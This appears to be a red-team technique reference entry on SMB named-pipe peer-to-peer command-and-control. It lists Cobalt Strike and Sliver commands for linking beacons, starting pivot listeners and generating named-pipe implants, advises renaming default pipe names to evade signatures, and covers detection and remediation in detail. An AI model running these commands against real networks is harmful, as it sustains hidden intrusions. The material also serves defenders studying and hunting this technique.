---
id: COMM-SMB-NAMED-PIPE-PEER-TO-PEER-C2
title: "SMB Named-Pipe Peer-to-Peer C2"
category: command-and-control
attack: ["T1071", "T1090.001", "T1572"]
platforms: ["windows", "ad"]
tags: ["smb", "named-pipe", "pivoting", "lateral-c2"]
tools: ["cobalt-strike", "sliver", "havoc"]
risk: medium
---
# SMB Named-Pipe Peer-to-Peer C2

> **ATT&CK:** T1071, T1090.001, T1572 · **Category:** Command & Control · **Platforms:** windows, ad · **OPSEC risk:** medium

## Overview

SMB named-pipe C2 links implants peer-to-peer over the Windows SMB protocol (TCP/445) instead of each beacon calling out to the internet. A 'child' beacon binds a named pipe (e.g. \\.\pipe\<name>) and a 'parent' beacon that already has egress relays the child's tasking and output through that pipe, so only one host needs outbound connectivity. This is the standard way to reach segmented or no-egress hosts during lateral movement, keeping most C2 traffic entirely inside the LAN and invisible to the perimeter.

## Commands

```bash
# Cobalt Strike: from a parent Beacon that has egress, connect to a child SMB Beacon on <TARGET> over its named pipe and resume tasking.
link <TARGET> \\.\pipe\<PIPE_NAME>
# Cobalt Strike: detach the parent from the child SMB Beacon; the pipe stays open so you can re-link later from another parent.
unlink <TARGET>
# Sliver: on an already-compromised egress host (the pivot session), start a named-pipe pivot listener that downstream implants connect to.
pivots named-pipe --bind <PIPE_NAME>
# Sliver: build an implant for the no-egress host that reaches the server through the pivot's SMB named pipe.
generate --named-pipe <PIVOT_HOST>/<PIPE_NAME> --os windows --save <OUTPUT.exe>
# On the target, enumerate active named pipes to confirm the beacon's pipe exists; this is also exactly how defenders hunt for suspicious pipe names.
[System.IO.Directory]::GetFiles('\\.\pipe\') | Select-String '<PIPE_NAME>'
```

## Detection & OPSEC

peer-to-peer SMB C2 is invisible to perimeter egress monitoring but very noisy to host and internal-network telemetry. Sysmon Event ID 17 (Pipe Created) and 18 (Pipe Connected) record every named pipe; default framework pipe names (Cobalt Strike's msagent_##, status_##, postex_####, and Sliver/Havoc defaults) are heavily signatured, so operators must rename them. Workstation-to-workstation SMB (TCP/445) is abnormal in most networks and stands out in Zeek smb/dce_rpc logs and NetFlow, where legitimate 445 traffic flows client-to-server/DC, not peer-to-peer. Windows Security Event 5145 (detailed IPC$ file-share access) and EDR process-to-pipe correlation (e.g. a LOLBin such as rundll32 creating a pipe that another host connects to) are strong tells. Hunt for pipes whose names match known tool patterns or that are created by unusual parent processes. Noise level: quiet at the perimeter, loud to a tuned Sysmon/EDR + internal NDR stack.

## Remediation

Block inbound SMB (TCP/445 and 139) between workstations with host-based firewall rules (Windows Defender Firewall via GPO) since endpoints rarely need to reach each other over SMB, and segment VLANs so only servers and domain controllers accept 445. Deploy a Sysmon configuration that logs pipe create/connect events (e.g. SwiftOnSecurity's config) and alert on known-malicious and anomalous pipe names, and on pipes created by LOLBins. Disable SMBv1, require SMB signing, and restrict the IPC$ share and null-session pipe access. Correlate Event ID 17/18 with 5145 and EDR network events to spot a host relaying C2 for a no-egress peer, and treat sustained workstation-to-workstation 445 as an incident.

## References

- https://attack.mitre.org/techniques/T1090/001/
- https://attack.mitre.org/software/S0154/
- https://sliver.sh/docs?name=Pivots

